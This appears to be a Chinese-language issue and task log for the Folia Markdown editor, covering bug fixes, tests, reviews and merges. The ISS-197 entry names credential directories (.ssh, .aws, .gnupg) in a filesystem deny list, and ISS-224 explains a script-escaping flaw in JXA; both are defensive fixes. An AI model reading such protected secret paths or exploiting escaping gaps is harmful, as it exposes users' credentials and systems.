- **验收状态:** 全量 Vitest 79 文件、842/842 通过（新增 14 项）；typecheck、lint、生产构建及 diff check 通过。旧 Vditor input 取消守卫移除后回归变红，恢复后通过；离线 `RUSTC_WRAPPER= cargo check --offline` 通过（1 项既有 dead_code warning）。默认 sccache 受沙箱拒绝，停用该构建缓存后检查成功。
- **2026-10-17 恢复检查点:** 原候选 `b5c5294837d2d8a92ef5e8aae4574498b32ee361` 与干净工作树完整保留；连接器只读确认此前没有远端分支/PR。同步 main `c8b7a5c0a34c8aff7c5275e43c9953148f2e7bef`，只对账 CHANGELOG/TASKS 的相邻新增条目；上游 JXA 修复保持原样，未混入窗口记忆。同步后全量单测仍 842/842，lint、生产构建（含 typecheck）、离线 cargo check 通过。
- **独立验收返修:** 手动重读期间的新编辑会令快照回填被拒绝，旧候选却清掉提示；新增回归先红后绿，现只在已提交会话确认回填成功后关闭提示。受控 RAF + 模拟 Vditor 规范化又复现了守卫残留；以写入代次绑定 RAF，新 source 等于当前值时释放旧守卫，旧 RAF 不解锁新写入。保存取消记 `save-cancelled`，无路径首次保存只发一组请求；对应回归先红后绿。全量单测 848/848，类型/生产构建/离线 cargo check 通过。
- **浏览器验证:** 受审查执行可在专用端口运行隔离 Chromium。最终复验曾在 Lute 未就绪切到 B 时显示 A，核依赖源码确认旧实例销毁后仍可能晚初始化写宿主；现按标签身份隔离 React 挂载节点。延迟 Lute、快速切换、完整会话提交后的输入归属、日志下载脱敏与清除已连续 6/6 通过；即时切走尚未提交的输入不在该输入验收范围。最终布局与滚动恢复共 60 项：46 通过、14 失败，其中滚动恢复 3/3；14 个布局失败逐项与 main 独立基线（43 通过、14 失败）完全相同，未扩大范围修改旧布局用例。
- **CI 接续:** PR #182 独立复审核可既有 P2/RAF 修复后，将 `e2e/tab-content-diagnostics.spec.ts` 纳入现有 Chromium job；保留全部原测试选择、依赖、runner 和权限。新提交的服务端 CI 结果以 PR checks 为准，不以本地 6/6 替代。
- **NOT_VERIFIED:** 原生保存对话框、WKWebView/ETV 未运行；未操作现有应用进程或读取真实用户文档。原用户偶发环境仍待诊断日志取证，Issue #179 保持开放。
- **2026-10-17 合并记录（maintainer 独立复核）：** [PR #182](https://github.com/cat-xierluo/Folia/pull/182) 经独立验收后 squash 合入 `main`，合并提交 `77b2b07ceb707e832f617c740557cc6bafe6bc47`。合并前由 maintainer 在候选分支上合入 #181 后的 main 并解决 CHANGELOG / ARCHITECTURE 冲突（merge 提交 `fbece25`：`### Added` 保留 #178/#179 两条，ARCHITECTURE 两节共存并保持层级），独立决策文件 `docs/diagnostics-decision.md` 迁入 DECISIONS.md 作 **DEC-147** 并删除（`b9ba894`）；最终 head `b9ba894` CI 三项全绿（含新 e2e 纳入 Chromium job）。复核要点：文件对象快照 CAS / 回调绑标签 / RAF 写入代次 / `key={activeTabId}` 按标签隔离宿主针对真实竞态类别，且原 init effect 本就按 filePath 重建、key 重挂代价仅限同路径标签；导出复用 `write_opened_document` 已核 Rust 校验（绝对路径 + 扩展白名单 + denied roots）允许新路径 `.md`。

#### ✅ ISS-224 「设为默认 Markdown 应用」JXA bundle id 转义漏掉反斜杠——含 `\` 的 identifier 会让脚本抛 SyntaxError 整体失效（外部贡献 PR #177 已合并；已随 v0.8.2 发布（2026-10-17）；2026-10-13 贡献者复核 ISS-222 时发现）

- **发现（ISS-222 修复的遗留缺陷）**：用户报告 0.8.1 安装版点击「设为默认 Markdown 应用」报 `LSSetDefaultRoleHandlerForContentType returned status -50`，排查确认根因即 ISS-222（该修复 commit 891255b 于 2026-09-22 合入 main，0.8.1 发布于 09-19，不含修复，属预期）。复核该修复时发现新缺陷：`build_set_default_markdown_jxa` 的转义 `bundle_id.replace('\'', "\\'")` 只替换单引号、不转义反斜杠，且函数注释声称「不含单引号 / 反斜杠等会破坏 JXA 字面量的字符」与实现不符。
- **根因（真机 osascript 实证）**：形如 `com.folia\` 的 identifier 经该转义后生成 `$.CFStringCreateWithCString($.NULL, 'com.folia\', ...)`——末尾反斜杠把收尾引号转义掉，字符串字面量不再闭合，JXA 抛 `SyntaxError: Unexpected identifier`，整个脚本失效；`com.fol\'ia` 组合同样必炸。当前 identifier `com.folia.reader` 不含特殊字符，属防御性修复，但转义既然存在就必须正确。
- **修法**：转义改为先反斜杠后单引号（`replace('\\', "\\\\").replace('\'', "\\'")`）——顺序不可反，否则替换引号时引入的 `\` 会被前一步二次转义成 `\\'` 语义错误形态。同步修正函数注释，如实描述转义顺序及其原因。
- **验证**：真机 A/B——旧转义下 trailing-backslash / backslash+quote 两形态均抛 SyntaxError，新转义下 4 种形态（正常 / 单引号 / 尾反斜杠 / 反斜杠+单引号）全部成功执行；修正版 JXA（真实 bundle id）本机实跑返回 0，`.md` 默认 handler 已成功注册为 `/Applications/Folia.app`。新增 2 个回归测试，变异验证：回退转义恰好这 2 个测试变红、恢复全绿。cargo test --lib 75/75（基线 73 + 2）；typecheck / lint 零错误；全量 vitest 113/113 通过。
- **2026-10-17 合并记录:** [PR #177](https://github.com/cat-xierluo/Folia/pull/177)（@Yillan-lamb 贡献；head `2e04345` 的 parent 即当时 main tip `e8f99e6`，零漂移）经 maintainer 独立复核后 squash 合入 `main`，合并提交 `f3d0ef00bc09ac22bbff674201d8299cfe08c141`，作者字段保留贡献者。复核要点：node 层 A/B 复现旧转义在尾反斜杠 / 反斜杠+单引号两形态下 SyntaxError、新转义 4 种形态语法通过且字面量值往返一致；全库仅此一处 JXA 插值点，无同型漏网；3 文件与声明范围一致；GitHub 的 cargo test / playwright e2e / typecheck+lint+test 三项检查全部通过（此前该贡献者的 fork PR 不触发 CI，本次已触发）。squash 预检时隐私门禁命中 CHANGELOG 第 78 行与 lib.rs 敏感路径黑名单测试夹具中既有的占位符用户目录（分别自 0a581dd、PR #143 起已在 main），均非本 PR 引入，已按 synthetic 例外本地登记。待下次发版在 release notes 行内 @致谢。

#### ✅ ISS-223 固定大纲与导出栏同时打开时 Markdown 正文被挤成窄条（PR #175 已合并；已随 v0.8.2 发布（2026-10-17），已安装版待自动更新）

- **现象:** 固定大纲与 Word/HTML 导出栏同时打开、任一侧栏调宽后，中间 Markdown 外壳仍占有空间，但真正正文区域会被压成每行数个字的窄条。
- **2026-09-27 实机补查:** Computer Use 启动 09-26 构建的 `.app`（进程路径确认来自仓库 bundle），真实 WKWebView 三栏布局仍有额外正文留白。定位 Vditor `setPadding()` 在内层 `.vditor-reset` 写入固定像素 padding；侧栏开合没有重新计算，外层百分比 padding 与其叠加。旧测试仍只量 `.vditor-ir` 外层净宽，补测真实段落后失败：默认 980px 下中间栏 400px，段落仅 196px。补修为打开导出栏时清除内层横向 padding，统一由外层自适应留白控制。
- **2026-09-27 验收:** 加强后的 E2E 2/2 通过：默认 980px 真实段落 ≥360px、1600px 三栏拖拽后真实段落 ≥400px；另覆盖 1280→980 缩放及 HTML 切换后段落宽度。typecheck、lint、前端生产构建、macOS `.app` bundle 构建、diff check 通过。Computer Use 重启补修后的 bundle（可执行文件时间 2026-09-27 00:32:29；PID 72195，路径 `src-tauri/target/release/bundle/macos/Folia.app/Contents/MacOS/folia`），打开《260920 从能用到可交付…_corrected.md》长文，在默认 980×680 窗口（Retina 截图 1960×1360）核对：固定大纲和 Word 预览同时可见、正文额外留白消失、纸张完整适配右栏；关闭并重开 Word、原生窗口放大再还原、滚动长段落后布局仍正常。截图保留在本次会话。此次原生布局复验 `PASS`；`/Applications/Folia.app` 尚未替换，正式发布不在本次范围。
- **2026-09-27 PR 前复核:** `cargo check` 通过（仅既有 dead_code warning）；`npm test -- --run` 76 文件、828 测试通过。布局 E2E 全量运行 57 项，其中 43 通过、14 失败；本次新增的三栏、真实正文宽度、980px 窗口和缩放断言均通过。失败集中在旧用例的欢迎页即有编辑器、旧设置项/文本等预期，以及复杂表格、旧右栏拖拽用例；全量 E2E 未达到绿色，需在 PR 审查中保留此事实，不能以新增用例通过代替全量通过。
- **2026-09-27 合并记录:** [PR #175](https://github.com/cat-xierluo/Folia/pull/175) 经范围与代码审查后 squash 合入 `main`，合并提交 `55f6d775898c16257270526ca96c922ec55c669f`；GitHub 的 typecheck/lint/test、富媒体 Playwright、cargo test 三项检查全部通过。完整布局 E2E 的本地 14 项失败已在 PR 中披露，尚未由这三项 CI 覆盖。
- **根因:** ISS-150 的最小宽度规则写成 `.right-panel-open .writing-layout > ...`，但两个 class 实际同挂在 `.main-content`，规则从未命中；右侧面板 `clamp()` 与拖拽上限也只按整个容器计算，没有扣除固定大纲及其 resizer。旧回归只断言未固定大纲时的外层 `.wysiwyg-editor-pane` 宽度，未测三栏和 Vditor 实际内容宽度。
- **修复:** 最小宽度选择器改为同元素组合 `.main-content.right-panel-open.writing-layout > ...`；主容器新增 `toc-pinned` 布局态，右栏 CSS clamp 与两侧拖拽上限统一扣除固定大纲、两个 resizer 和 480px 主区保护线。Word / HTML 继续共用同一右栏规则。
- **验证:** 新增 Playwright 三栏回归先红后绿：修复前主编辑器实测 342px，修复后 480px、Vditor 净正文 412.8px、右栏未越界；浏览器手工拖至大纲 480px + 右栏约 600px 得到同样 DOM 测量。相关 E2E 6/6、AppLayout 单测 16/16、typecheck、lint、build、diff check 通过。
- **2026-09-24 首次补修（已被 09-26 方案取代）:** 上轮回归只用 1600px；默认 980px 放不下 260px 大纲 + 480px 正文 + 360px 导出栏 + 18px 手柄。首次尝试在空间不足时把大纲退回浮动轨道，开发版与生产预览 E2E 通过，但用户明确要求固定大纲保持可见，故未采用该布局行为。首次 `.app` bundle 构建成功，DMG 打包脚本失败；安装包未替换。
- **2026-09-26 用户反馈后调整:** 固定大纲与右栏始终并排。默认 980px 时大纲显示宽度从偏好值 260px 临时压到约 202px，正文约 400px，Vditor 左右内边距各约 12px；关闭右栏恢复大纲偏好宽度。另发现 Word 纸张仍按旧 `rightPanelWidth=460px` 缩放，实际右栏仅 360px，测试实测纸张约 444px 被裁切；现将右栏实际布局宽度传入 Word 预览缩放。新增 980px 回归先红后绿，断言固定大纲、正文净宽、内边距、右栏边界和纸张宽度；开发版 E2E 2/2、生产构建预览 E2E 1/1、AppLayout 单测 16/16、typecheck、lint、build、macOS `.app` bundle 构建通过。已安装应用尚未替换，WKWebView 安装包交互复验仍为 `NOT_VERIFIED`。

#### ✅ ISS-222 「设为默认 Markdown 应用」osascript JXA 调用必败 -50（L1 直接修复，2026-09-22 用户会话报告；根因两层叠加：SDK 参数顺序 + JXA CFStringRef 桥接，C 探针实证）

- **发现（用户报告）**：设置页「设为默认 Markdown 应用」点击报 `LSSetDefaultRoleHandlerForContentType returned status -50`，从未成功过。
- **根因（本机实证，两层叠加，各自单独修都不够）**：
  1. **参数顺序**：macOS SDK（LSInfo.h）真实签名是 `LSSetDefaultRoleHandlerForContentType(contentType, role, handlerBundleID)`——role 第 2 参、bundle ID 第 3 参；初版按同家族 `LSSetDefaultHandlerForURLScheme(scheme, bundleID, role)` 的直觉写成 `(uti, bundle, 0xFFFFFFFF)`，role 槽位收到 CFStringRef、bundleID 槽位收到整数 → `paramErr(-50)`。
  2. **JXA 桥接**：JXA 调 C 函数不会把 JS 字符串自动桥接为 `CFStringRef` 参数，必须 `$.CFStringCreateWithCString` 显式构造；直接传字面量同样 -50。
  - 排查路径：JXA 原样复现 -50 → 仅修参数顺序仍 -50 → 读 SDK 头文件（LSInfo.h 签名）定位顺序 → C 原生（clang 直调 CoreServices）正确顺序即成功（status 0，handler 回读 com.folia.reader）→ JXA「显式 CFString + 正确顺序」返回 0，两层修全才通。
- **修法**：`build_set_default_markdown_jxa` 重写——显式构造 UTI / bundle 两个 CFStringRef，按 SDK 顺序传参；单测新增参数顺序回归断言（字面锁定 `(uti, 0xFFFFFFFF, bundle)`）与 `CFStringCreateWithCString` 存在性断言。
- **验证**：cargo test --lib 73/73；修正版 JXA 本机实跑返回 0，`LSCopyDefaultRoleHandlerForContentType` 回读 handler = com.folia.reader（排查中已用修正调用把用户机器的默认 handler 注册成功）；`.md` / `.markdown` 两扩展名 mdls 均映射 `net.daringfireball.markdown`，UTI 覆盖确认。设置页按钮真机复验待下一版本发布。

#### ✅ ISS-221 重读失败路径（pathInvalid）解除 ISS-209 autosave 守卫——残留空写窗口（Issue #151 随关，2026-09-19 squash merge 9d5645d / PR #172；TDD 红→绿 + 变异验证拆守卫即红；CI 三绿）

- **发现（PR #150 review MINOR-2，登记 Issue #151）**：降级恢复 tab（content=''、dirty=true、draftPersisted=false）重读失败（文件被删 / 暂时性 IO 错误）→ `markPathInvalid` 置 `pathInvalid=true` → `reloading` 派生式含 `!pathInvalid` 而翻 false → ISS-209 守卫解除；此时 800ms autosave tick 仍满足 dirty+path 条件 → `saveFile('')`——已删文件被 `std::fs::write` 重建为空文件，暂时性 IO/锁错误则盘上原文件被空内容覆盖。
- **修法（Issue #151 候选 B，guard 与 reloading 同源收口）**：`AppLayout` autosave effect 守卫由 `if (reloading) return;` 扩为 `if (reloading || activePathInvalid) return;`，`activePathInvalid` 入 deps。pathInvalid tab 路径已不可信，静默写盘比不写更糟——用户内容由 session 草稿兜底，显式落盘走「另存为」（ISS-42）。候选 A（reducer 顺带清 dirty）语义也成立但会连带改变 close-dirty 确认等行为，超出本窗口修复范围，未取。
- **验证**：新增 `AppLayoutAutoReload.test.tsx` ISS-221 组 2 用例（重读失败转 pathInvalid 后 800ms 不 saveFile / pathInvalid 期间用户输入同样不 autosave）；变异验证：临时拆掉新守卫 → 恰好 2 用例变红，恢复后全绿（防空转）；typecheck / lint 零错误；全量 vitest 失败集合与 pristine main 逐条一致（本机 124 项既有基线）。

#### ✅ ISS-219 Word 导出 raw IPC 在真实 WKWebView 退化为 JSON 后失败（原 #167，因 fork 冲突由 maintainer 承接 PR #170，2026-09-19 squash merge 97e1080；改号说明：原登记 ISS-218/DEC-143 与 PR #169 撞号，归档为 ISS-219/DEC-144；承接 PR CI 三绿（typecheck/lint/test、cargo、e2e）+ maintainer 合并树本地 cargo 73/73；CHANGELOG 自动合并错入 [0.8.0] 段已纠正回 Unreleased；残余移交：裸 ArrayBuffer 真 WKWebView 是否仍走 InvokeBody::Raw（ETV 场景 D 待跑，最坏情形持续 JSON fallback——功能正常但 ISS-215 内存收益回归）+ macOS 真机 .docx 落盘复核）

- **现象:** macOS Folia 导出 Word 弹窗报错：`write_binary_export expects a raw binary body (application/octet-stream), got JSON`，目标文件未生成。
- **根因:** ISS-215 把导出请求改为 raw body 后，Rust 命令对所有 `InvokeBody::Json` 一律拒绝；但 Tauri 的二进制传输允许平台/WebView 降级为 JSON 数字数组，且已发布的 ISS-201 前端仍可能发送 `{ path, bytes }` JSON 对象。该路径此前明确标记 `NOT_VERIFIED`，单测只覆盖了下层 `write_export_bytes`，没有覆盖请求体分派。
- **验收:** 前端直接发送 `ArrayBuffer` 且不手工覆盖 content-type；Rust 同时接受 raw、JSON array fallback、旧 `{ path, bytes }`，三路复用既有 `.docx`/绝对路径/denied-root/200MB 校验链；非法 JSON byte fail-closed；补 Rust 回归测试与 macOS WKWebView 真机导出（真机落盘与 raw 通道仍为 NOT_VERIFIED，移交跟进）。

#### ✅ ISS-218 iCloud「优化 Mac 存储」卸载本地副本被自动重读误判为外部修改——文件被强拉回本地 / 弱网读空致编辑器空白 + autosave 覆盖原文风险（已 PR #169，2026-09-19 squash merge 2b685a8；fork 分支无 CI 记录，maintainer 本地独立复跑 cargo 70/70 + PR 新增前端 8 用例全绿、124 项本机既有基线失败与 pristine main 逐条一致后合并；残余移交见下方「未覆盖」）

- **发现（用户报告 + 本机取证）**：在 iCloud 同步目录打开 md，离开一段时间后回到 Folia 页面空白。本机环境：`~/Documents` 开启「桌面与文稿」同步（`~/Library/Mobile Documents/com~apple~CloudDocs/Documents -> ~/Documents`）、`com.apple.bird optimize-storage = 1`、磁盘余量 4.7GB（98%）——iCloud 会积极卸载不常访问的文件（连数日前用过的 `node_modules` 也被整批卸载为占位）。
- **根因（已实锤，三组探针实验：`FileManager.evictUbiquitousItem` 主动卸载 + notify 6.1.1 监听 + 模拟 150ms 防抖重读）**：
  - 卸载瞬间 notify 上报 `Modify(Metadata(Extended))` + `Modify(Data(Content))`，`map_event_kind` 全部映射为 `modify` → 前端 ISS-188 自动重读。**事件层无法区分卸载与真实写入**（FSEvents 对 dataless 转换同样报 Data(Content)）。
  - 有网络：`std::fs::read` 对占位文件阻塞按需下载（118KB 684ms / 782B 280ms）后返回完整内容——不空白，但**刚卸载的文件被 Folia 立刻拉回本地**，随后下载完成又连发 4 个 Modify 事件再次重读（与系统优化存储对抗）。
  - 弱网 / 同步中间态：读回空文档 → `updateActiveFile(() => opened)` 静默覆盖 → 编辑器空白；≤256KB 的 tab 由 session 整体持久化，空草稿固化到 localStorage（重启依旧空白、`draftPersisted=true` 不再重读）；用户敲键 → dirty → autosave 800ms 以空内容覆盖磁盘原文（ISS-209 同类数据丢失链，触发条件不同）。
  - 可靠判据（实测）：卸载 / 按需下载 / 上传回写只改 ctime，**mtime 与长度不变**；真实写入必改 mtime（APFS 纳秒）或长度；已卸载文件 `st_flags` 含 `SF_DATALESS (0x40000000)`（实测 `0x40000060`）。对已卸载文件直接 `write` 安全（先下载再覆盖）。
- **实施（fix/icloud-evicted-file-blank）**：
  - `src-tauri/src/lib.rs`：watcher 回调对 Modify 事件按路径 stat 分流（`classify_modify`）——dataless → emit `evicted`；(mtime, len) 指纹与上次一致 → 不转发；否则 `modify`。指纹表随 watcher 闭包存活（`Arc<Mutex<HashMap>>`），watch 单文件时初始化，Remove 事件清条目，stat 失败 fail-open。`read_opened_document_bytes` 新增 `ensure_read_back_complete`：stat 非空而读回 0 字节 → Err。
  - `src/services/fileWatchService.ts`：`WatchEventKind` 增 `evicted`，payload 白名单同步。
  - `src/services/reloadGuard.ts`（新，零依赖）：`isSuspiciousEmptyReload(opened, current)`——读回空且当前非空（docx 除外）。`AppLayout.performReload` 命中即走 `externalChangeBlocked` 提示不覆盖；`handleExternalChangeReload`（用户主动）不经守卫。
- **验证**：cargo test 70/70（+11：读空守卫 3 / 分流 7 / 真实文件指纹 1）；前端 `reloadGuard.test.ts` 4、`fileWatchService.test.ts` evicted 白名单、`AppLayoutAutoReload.test.tsx` ISS-218 组 4（evicted 不重读 / 空读不覆盖出提示 / 手动重载放行 / 空对空不误伤）；typecheck / lint / build 见 PR。
- **未覆盖 / 移交**：无网络下卸载后重读的失败路径（`read` 报错 → 前端 console.warn 保留内容）NOT_VERIFIED——不改系统网络设置无法复现，行为由 Rust Err 路径 + 前端 catch 既有逻辑保证。`evicted` 事件暂未在 UI 呈现（可观测性留口子：StatusBar 提示「本地副本已由 iCloud 卸载」可另立）。Windows/Linux：`is_dataless` 恒 false，指纹分流仍生效（OneDrive/Dropbox metadata-only 事件同样不再触发重读）。

#### ✅ ISS-217 远程图片在弱网/系统代理黑洞下静默挂起——无反馈、不自愈、无重试（已 PR #168，2026-09-14 squash merge 93655a4；对抗式 review 一轮 REQUEST_CHANGES→修复 I1/I2→复核 APPROVE〔reviewer 独立 worktree 复跑 51/51 + 红绿判别验证〕；CI 三绿后合并；残余 Minor：R2 快速双击 30s 窗口内条目瞬时消失〔自愈〕可加前缀守卫、R4 服务层二报 src 断言——登记跟进不阻塞）

- **发现（用户报告 + 真机取证）**：打开含 43 张腾讯云 COS webp 的 139KB 长文（养虾日记 Vol21）时图片全部不显示，IR 区呈现原始 markdown 语法。用户观察「超长文档易出现」。
- **根因（已实锤，非 folia 渲染 bug）**：用户系统代理 PacketTun（127.0.0.1:1082，HTTP+HTTPS 系统代理）当时对 `cos.ap-shanghai.myqcloud.com` 转发黑洞。WKWebView 遵守系统代理 → 全部图片请求挂起 60s+ 后逐个失败（约每 10s 一张 trickle error）；终端 curl 不走系统代理故直连 0.4s 秒通，造成「链接有效但软件不显示」的假象。对照证据：`curl -x 127.0.0.1:1082` = HTTP 000 超时；直连 = 200。CSP(img-src https:)/ATS/localImageResolver(https 跳过)/sanitize(DOMPurify 保留 img) 四层静态全排除。
- **实施（2026-09-14，feat/iss-217-remote-image-watchdog，A+B 均做）**：
  - `remoteImageLoadService.ts`：懒加载 pass（远程 img 加 `loading="lazy"`，DOMPurify 白名单含 loading、ISS-187 observer 不过滤该属性，无回路）+ 挂起看门狗（IntersectionObserver 判定「进入视口」+ sweep，30s 未 complete 报 timeout 诊断）+ `retryRemoteImageByUrl`（同元素改写 `?folioRetry=N` 唯一 URL 强制重发；带 query 的预签名 URL 走 remove→RAF 恢复兜底）。
  - `WysiwygEditorPane.tsx`：诊断记账收敛到共享 `reportDiagnostic`（timeout↔error 同路径升级替换、修 ISS-208 遗留 seen 分支不 flush 缺陷）、banner 截断 3 条 + 「还有 N 张」汇总行 + 批量重试、`MediaPlaceholder.onRetry` 首次接线、诊断 effect deps 收紧 `[filePath, retryKey]`（修跨文档陈旧诊断）。
  - **实现期实证修正（Playwright 探针，Chromium 131）**：① 挂起中的请求 `img.currentSrc` 为空串（eager/lazy 皆然，响应到达才设置）——看门狗「已开始加载」判定不能用 currentSrc，改用 IntersectionObserver；② 同 URL 的任何重启方式（新元素/克隆/属性重设）都被浏览器按 URL 去重到挂起中的在途请求上永不重发——唯一确定的重启是让 URL 唯一（`?folioRetry=N`）。
- **验证**：815/815 单测（T1-T11 全 TDD 先红后绿）+ typecheck/lint 零错 + 新增 e2e `remote-image-watchdog.spec.ts` 全链路（counter-route 黑洞→timeout 占位→重试放行→加载成功→条目清除→源码 round-trip 零污染，43s）+ 真机 WKWebView（30s 内占位出现截图 A、挂起中重试不崩溃不整页 reload 截图 B、Cmd+S 落盘字节零污染）。e2e 回归：resource-failure-matrix 4/5 过（illegal-mermaid 在 main 同挂，pre-existing）；wysiwyg-bold-marker 5/5 main 同挂（pre-existing，已记入本地 e2e 预存失败清单）。
- **review 轮次（2026-09-14）**：I1 持续黑洞二次重试静默删条目+看门狗死亡〔修法 armedSrc 重置 + unobserve→re-observe 依赖 IO 初始回调，e2e/真机双击实证〕、I2 round-trip 补 folioRetry= 泄漏守卫、M1-M3 清理。R1（WKWebView re-observe）真机双击重试验证条目存活关闭。**教训**：本地 lint 验证曾漏检 prefer-const（CI 兜住）——lint 结论须看到退出码/输出末行，不能凭 tail 空行推断。

#### ✅ ISS-197 fs 插件 deny-only scope + write_managed_asset 强制约束（已 PR #135，2026-08-29 squash merge 5c97cd1；对抗式 review 设计确认正确、0 阻塞；LOW 加固项并入 ISS-201、deny 大小写真机验证移交 NOT_VERIFIED）

- **发现:** Tauri v2 ACL「allow 列表为空 = 放行一切」,capabilities 4 条 fs:allow-* 无 scope 约束,lib.rs 自定义命令的白名单/黑名单可被 `invoke('plugin:fs|read_file',…)` 直接绕过。
- **修复:** deny-only fs:scope（/etc /private/etc /dev /private/dev $HOME/{.ssh,.aws,.gnupg,.kube} 含 /** 变体）+ write_managed_asset 五层校验（绝对路径/denied-root/20MB 上限/rel 恰两段/图片扩展名白名单 + canonicalize 防 .. 逃逸）+ read_opened_document 绝对路径强制；Rust/前端 derive_doc_base_name parity 专项测试；54 Rust 测试全过。
- **review 跟进:** LOW——write_managed_asset canonicalize(parent) 的末段 symlink 窗口（并入 ISS-201 评估）；deny 规则大小写/真实挂载点的 WKWebView 真机验证（NOT_VERIFIED 移交用户）；`cargo test` 纳入 CI 建议另立跟进。

#### ✅ ISS-196 图片资产按当前文档内容锚定落盘——跨 tab 污染数据丢失（已 PR #133，2026-08-29 squash merge 8a1d0e0；对抗式 review APPROVE 0 MAJOR；MINOR-1 文本写盘失败后 blob 引用无自愈登记为已知跟进、MINOR-2/3 存量问题另立 ISS-210/211）

- **发现:** persistPendingImageAssets 落盘时不区分资产属于哪个文档,共享 hash 的图片资产会把 A tab 的 pending 图片写进 B 文档的 `<doc>.assets/`,且 markPersisted 全局清 objectUrl 致其它 tab 引用死链。
- **修复:** 按当前文档 content 过滤(objectUrl 唯一锚点)+ persistedInto 记录按文档判定,三分支保存入口各传对应 content。

#### ✅ ISS-199 useSession 跨窗口事件监听按每键重绑（已 PR #153，2026-08-28 squash merge 325594c；stateRef 现算 + deps 收敛 []；AppLayout 快捷键同模式评估为低风险不修〔同步重绑无空窗〕；review 迟到超时，以 diff 复核〔6 处引用全迁 stateRef、零闭包残留〕+ CI 双绿 + TDD 断言决策合并）

- **发现:** `src/hooks/useSession.ts` 监听 effect 以 `[state.tabs]` 为依赖——打字每键都触发 cleanup/unlisten + 动态 import + 重新 listen，监听空窗期可能错过 `window:closed` / `tab:merge-back` 事件。同模式散布于 AppLayout 键盘快捷键 effect（依赖含每键重建的 handleSave 等）。
- **影响:** tear-off 场景偶发丢回收事件；无谓的绑定开销。
- **建议:** 监听器内经 ref 读最新 state（`stateRef` 已存在），effect 依赖收敛为 `[]` / 稳定项。

#### ✅ ISS-200 关窗确认流 closing 守卫可被重绑击穿 + 通用 IO 错误用户零反馈（已 PR #152 + #154，2026-08-28 merge d512f62/788803d；closingRef 跨重绑 + notifyIoError 三语原生提示；#152 因 review 迟到按复核路径合并后被 review 抓出 2 MAJOR〔双重弹窗/假测试〕,#154 全部落地并撤回不实证据——「diff 复核 + CI」路径对跨文件交互改动不充分,此后此类一律等 review）

- **发现:** (1) `AppLayout.tsx` 关窗确认流的 `let closing = false` 是 effect 局部变量、deps 含 tabs——dirty 弹窗期间 autosave 改变 tabs 触发重绑后可并发进入第二条关闭流，孤儿 promise；(2) `handleOpenPath` / 快捷键调用 async handler 无 catch、fileService 仅对 oversized/denied-path 两类弹提示，文件被移走 / 编码异常 / 磁盘满等全部 unhandled rejection。
- **建议:** closing 提升为 ref 级标志；handleOpenPath/handleSave 包统一 toast / 原生 message 兜底。

#### ✅ ISS-209 降级 tab 恢复与 autosave 竞态——重读窗口内理论上可 saveFile('') 覆盖磁盘文件（已 PR #150，2026-08-28 squash merge 22cf2fe，Issue #149 随关；reloading 守卫零新增状态；review MINOR-1 空转测试已修〔变异验证〕，MINOR-2 残留窗口登记 Issue #151〕）

- **发现:** PR #148 review MINOR-1:降级恢复 tab 带 dirty=true 时,重读 effect(异步)与 autosave 800ms 定时器有竞态,重读超 800ms 理论可清空磁盘文件。main 既有同类窗口(ISS-42),#148 扩大暴露面;docx 免疫。修法推荐抑制 autosave(重读窗口)或重置 dirty,验收见 Issue #149。

### Rust 运行时依赖安全补丁（2026-12-29 安全专项）

- **依据：** 使用 RustSec 官方公告库 2026-12-29 快照 `a55cc7f` 与 Cargo semver 本地匹配 573 个锁定 registry 版本的 145 条相关公告；版本命中 37 条（21 vulnerability、6 unsound、10 unmaintained）。反向图确认 serde_json 为直接/IPC 依赖，rustls / webpki / url 进入 updater 与平台运行时；不将版本命中直接等同可利用漏洞。
- **范围：** 仅锁文件十个窄补丁版本：serde_json、rustls、rustls-webpki、webpki-root-certs、url、cookie、anyhow、event-listener、rustix 及随 URL 的 form_urlencoded。保留原 Windows 依赖边，不改 Tauri/plugin 版本、不扩大权限、不碰已有 PR 的代码。
- [x] 同一 RustSec 快照复核：命中 37→23（vulnerability 21→10、unsound 6→3、unmaintained 10 不变），消除 14 条匹配，无新增。剩余多项需 Tauri/plist 等上游版本协同，不混入本次窄补丁。Windows updater 的 zip 解包发生在 updater 签名校验后的正常下载链路；Mac 图不含 zip/rkyv，quick-xml 由 plist 引入；未证明这些公告的实际攻击可达性。
- [x] 最终锁文件经 macOS 与 x86_64 Windows 的 Cargo metadata --locked 解析通过；macOS Rust 95 项、cargo check、typecheck、严格 lint、Vitest 86 文件 / 1113 项、生产 build（最大 JS chunk 372.77 kB）通过；临时已有 Chromium 1255 布局 E2E 58/58。未实测 Windows 编译/安装或真实 updater 网络流程，CI 待回执，未合并。

### 收口 / 演进类

#### ✅ ISS-230 应用内反馈指引（Issue #187 轻量版；外部建议 2026-10-19，maintainer 拍板不做后端收件箱；PR #191 已合并 bbedaf1；已随 v0.8.3 发布（2026-10-20））

- **需求与取舍:** 外部用户建议应用内反馈窗口 + Supabase 收件箱（自动附诊断、作者回复、未读红点）。maintainer 2026-10-19 拍板：**不引入后端**（云数据库 / 客户端嵌 token / 审核与隐私声明，与 v0.8.2 诊断日志「仅手动导出、零自动上传」立场冲突），直发 issue 也因需客户端凭据不做；采纳轻量指引版（issue 已回复）。顶栏固定入口暂不做，收在设置 → 关于。
- **实现:** 新增 `feedbackService`（环境信息收集 / 反馈 Markdown 生成 / 预填 new-issue URL 生成 / 受控文本导出）+ AboutSection「问题反馈」卡片：描述 textarea（空描述拦截）+「打开 GitHub 反馈页」（完整 Markdown 复制到剪贴板〔失败不阻塞并如实提示〕+ 打开预填标题/环境/描述的 issue 页，URL 正文按 9 倍编码膨胀保守截断至 650 原始字符）+「另存为 Markdown」兜底（复用 exportDiagnosticLog 同款 save 对话框 / blob 下载通道，不扩权限）+ 诊断日志附带指引。i18n 三语 12 键；生成物（Markdown / issue 模板）用英文标签、UI 本地化。
- **验证:** 新增 `feedbackService.test` 4 项（环境收集 / Markdown 结构 / 预填 URL / 截断预算）+ AboutSection 集成 4 项（复制+打开+文案、空描述拦截、本地下载兜底、剪贴板被拒仍打开）；typecheck / lint / build / 全量 vitest 通过；e2e 结果见 PR。
- **状态:** 2026-10-19 [PR #191](https://github.com/cat-xierluo/Folia/pull/191) squash 合入 `main`，合并提交 `bbedaf1fd3e42ad74fd0eaf016d9440a645801f1`，CI 三项全绿。Issue #187 保持开放：顶栏固定反馈入口（issue 原建议）未做，设置入口先行，观察实际使用后再议。已随 v0.8.3 发布（2026-10-20）；待报告者升级到 v0.8.3 试用后再关闭。

#### ✅ ISS-228 工具栏撤销/重做入口（Issue #186 Part A；外部建议 2026-10-19；PR #188 已合并 c79e55f；已随 v0.8.3 发布（2026-10-20））

